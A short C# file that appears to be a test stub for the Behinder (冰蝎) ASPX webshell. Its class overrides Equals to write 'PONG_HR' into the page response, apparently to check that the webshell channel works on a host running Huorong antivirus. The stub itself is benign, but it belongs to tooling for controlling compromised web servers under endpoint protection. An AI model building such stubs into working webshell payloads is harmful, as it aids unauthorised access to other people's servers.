using System;

// 冰蝎 ASPX payload 契约：全局命名空间类 U + override Equals(Page)
// 写 PONG_HR 到响应体，验证 火绒 环境协议链路
public class U
{
    public override bool Equals(object o)
    {
        try
        {
            var resp = o.GetType().GetProperty("Response").GetValue(o, null);
            var stream = resp.GetType().GetProperty("OutputStream").GetValue(resp, null);
            var bytes = System.Text.Encoding.UTF8.GetBytes("PONG_HR");
            stream.GetType().GetMethod("Write", new Type[] { typeof(byte[]), typeof(int), typeof(int) })
                  .Invoke(stream, new object[] { bytes, 0, bytes.Length });
            stream.GetType().GetMethod("Flush").Invoke(stream, null);
        }
        catch { }
        return true;
    }
}
